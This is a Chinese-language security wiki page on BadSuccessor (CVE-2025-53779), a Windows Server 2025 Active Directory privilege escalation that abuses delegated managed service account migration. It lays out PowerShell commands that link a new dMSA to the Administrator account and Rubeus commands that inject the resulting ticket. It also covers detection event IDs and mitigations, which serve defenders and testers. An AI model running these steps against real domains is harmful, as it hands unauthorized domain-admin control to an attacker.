# <span class="translation-source-anchor" id="badsuccessor-privilege-escalation-via-delegated-msa-migration-abuse"></span>BadSuccessor：通过滥用委派 MSA 迁移实现权限提升

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概述

委派托管服务帐户（**dMSA**）是 **gMSA** 的下一代继任者，随 Windows Server 2025 一同推出。合法的迁移工作流允许管理员使用 dMSA 替换*旧*帐户（用户、计算机或服务帐户），同时以透明方式保留权限。该工作流通过 PowerShell cmdlet（例如 `Start-ADServiceAccountMigration` 和 `Complete-ADServiceAccountMigration`）开放，并依赖 **dMSA 对象**的两个 LDAP 属性：

* **`msDS-ManagedAccountPrecededByLink`** – 指向已被取代（旧）帐户的*可分辨名称链接*。
* **`msDS-DelegatedMSAState`**       – 迁移状态（`0` = 无，`1` = 进行中，`2` = *已完成*）。<sup>[[1]](#references)</sup>

如果攻击者可以在 OU 中创建**任意** dMSA，并直接操纵这两个属性，LSASS 和 KDC 就会将该 dMSA 视为所链接帐户的*继任者*。当攻击者随后以该 dMSA 身份进行身份验证时，**便会继承所链接帐户的全部权限**——如果链接的是 Administrator 帐户，权限最高可达 **域管理员**。<sup>[[1]](#references)</sup>

Unit 42 于 2025 年将此技术命名为 **BadSuccessor**。Microsoft 随后为其分配了 **CVE-2025-53779**，并于 **2025 年 8 月**发布了安全更新。此技术仍与未打补丁的 Windows Server 2025 环境有关，也与危险 OU 委派的审查有关。<sup>[[1]](#references)[[2]](#references)[[6]](#references)</sup>

在已打补丁的域控制器上，如果攻击者也能够写入目标帐户的迁移属性，[双向 dMSA 迁移](acl-persistence-abuse/BadSuccessor.md#bettersuccessor-after-the-kdc-patch)仍可能暴露该目标帐户。与原先针对任意目标的攻击相比，这种情况的范围更窄。

### <span class="translation-source-anchor" id="attack-prerequisites"></span>攻击前提条件

1. 一个*获准*在**组织单位 (OU)** 中创建对象的帐户，*并且*至少具有以下权限之一：
   * `Create Child` → **`msDS-DelegatedManagedServiceAccount`** 对象类
   * `Create Child` → **`All Objects`**（通用创建权限）
2. 能够通过网络连接到 LDAP 和 Kerberos（标准域加入场景/远程攻击）。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="enumerating-vulnerable-ous"></span>枚举存在漏洞的 OU

Unit 42 发布了一个 PowerShell 辅助脚本，用于解析每个 OU 的安全描述符并突出显示所需的 ACE：<sup>[[1]](#references)</sup>

```powershell
Get-BadSuccessorOUPermissions.ps1 -Domain contoso.local
```

在底层，该脚本会对 `(objectClass=organizationalUnit)` 执行分页 LDAP 搜索，并检查每个 `nTSecurityDescriptor` 是否包含

* `ADS_RIGHT_DS_CREATE_CHILD` (0x0001)
* `Active Directory Schema ID: 31ed51fa-77b1-4175-884a-5c6f3f6f34e8`（对象类 *msDS-DelegatedManagedServiceAccount*）

## <span class="translation-source-anchor" id="exploitation-steps"></span>利用步骤

一旦识别出可写 OU，攻击者只需进行 3 次 LDAP 写入：<sup>[[1]](#references)</sup>

```powershell
# 1. Create a new delegated MSA inside the delegated OU
New-ADServiceAccount -Name attacker_dMSA \
                     -DNSHostName host.contoso.local \
                     -Path "OU=DelegatedOU,DC=contoso,DC=com"

# 2. Point the dMSA to the target account (e.g. Domain Admin)
Set-ADServiceAccount attacker_dMSA -Add \
    @{msDS-ManagedAccountPrecededByLink="CN=Administrator,CN=Users,DC=contoso,DC=com"}

# 3. Mark the migration as *completed*
Set-ADServiceAccount attacker_dMSA -Replace @{msDS-DelegatedMSAState=2}
```

复制完成后，攻击者只需以 `attacker_dMSA$` 身份**登录**，或请求 Kerberos TGT——Windows 将构建*被取代*账户的令牌。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="automation"></span>自动化

有多个公开的 PoC 可封装整个工作流，包括密码检索和票据管理：

* SharpSuccessor（C#）– [https://github.com/logangoins/SharpSuccessor](https://github.com/logangoins/SharpSuccessor)<sup>[[3]](#references)</sup>
* BadSuccessor.ps1（PowerShell）– [https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)<sup>[[4]](#references)</sup>
* NetExec 模块 – `badsuccessor`（Python）– [https://github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>后渗透

```powershell
# Request a TGT for the dMSA and inject it (Rubeus)
Rubeus asktgt /user:attacker_dMSA$ /password:<ClearTextPwd> /domain:contoso.local
Rubeus ptt /ticket:<Base64TGT>

# Access Domain Admin resources
dir \\DC01\C$
```

## <span class="translation-source-anchor" id="detection--hunting"></span>检测与狩猎

在 OU 上启用**对象审核**，并监控以下 Windows 安全事件：<sup>[[1]](#references)[[2]](#references)</sup>

* **5137** – 创建 **dMSA** 对象
* **5136** – 修改 **`msDS-ManagedAccountPrecededByLink`**
* **4662** – 特定属性更改
  * GUID `2f5c138a-bd38-4016-88b4-0ec87cbb4919` → `msDS-DelegatedMSAState`
  * GUID `a0945b2b-57a2-43bd-b327-4d112a4e8bd1` → `msDS-ManagedAccountPrecededByLink`
* **2946** – 为 dMSA 颁发 TGT

关联 `4662`（属性修改）、`4741`（创建计算机/服务账户）和 `4624`（后续登录）事件，可快速发现 BadSuccessor 活动。XDR 解决方案（如 **XSIAM**）提供可直接使用的查询（参见参考资料）。<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="mitigation"></span>缓解措施

* 应用 Microsoft 针对 **CVE-2025-53779** 发布的安全更新，并核实每台 Windows Server 2025 域控制器的补丁级别。<sup>[[6]](#references)</sup>
* 遵循**最小权限**原则——仅将*服务账户*管理权限委派给可信角色。
* 从不明确需要此权限的 OU 中移除 `Create Child` / `msDS-DelegatedManagedServiceAccount`。
* 监控上述事件 ID，并在*非 Tier-0*身份创建或编辑 dMSA 时发出警报。

## <span class="translation-source-anchor" id="see-also"></span>另请参阅


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [BadSuccessor：滥用 dMSA 提升 Active Directory 中的权限 – Akamai](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [2] [Unit42 – 当良好账户变坏：利用委派托管服务账户](https://unit42.paloaltonetworks.com/badsuccessor-attack-vector/)
- [3] [SharpSuccessor 概念验证](https://github.com/logangoins/SharpSuccessor)
- [4] [BadSuccessor.ps1 – 渗透测试工具合集](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)
- [5] [NetExec BadSuccessor 模块](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/badsuccessor.py)
- [6] [Microsoft 安全响应中心 – CVE-2025-53779](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-53779)

{{#include ../../banners/hacktricks-training.md}}
